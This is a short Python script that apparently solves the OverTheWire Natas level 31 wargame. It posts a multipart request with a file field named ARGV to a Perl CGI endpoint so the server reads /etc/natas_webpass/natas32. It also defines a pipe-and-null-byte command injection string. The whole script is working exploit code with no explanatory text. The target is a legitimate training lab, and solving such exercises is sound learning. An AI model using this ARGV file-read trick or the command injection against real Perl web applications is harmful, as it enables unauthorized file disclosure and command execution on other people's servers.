import requests

URL = "http://natas31.natas.labs.overthewire.org"
AUTH = ("natas31", "<password>")
COMMAND = "| date \x00"

def upload():
    response = requests.post(
        URL + "/index.pl?/etc/natas_webpass/natas32",
        auth=AUTH,
        files=[
            ("file", (None, "ARGV")),
            ("file", ("dummy.csv", "a,b,c\n")),
        ],
    )
    print(response.text)


upload()








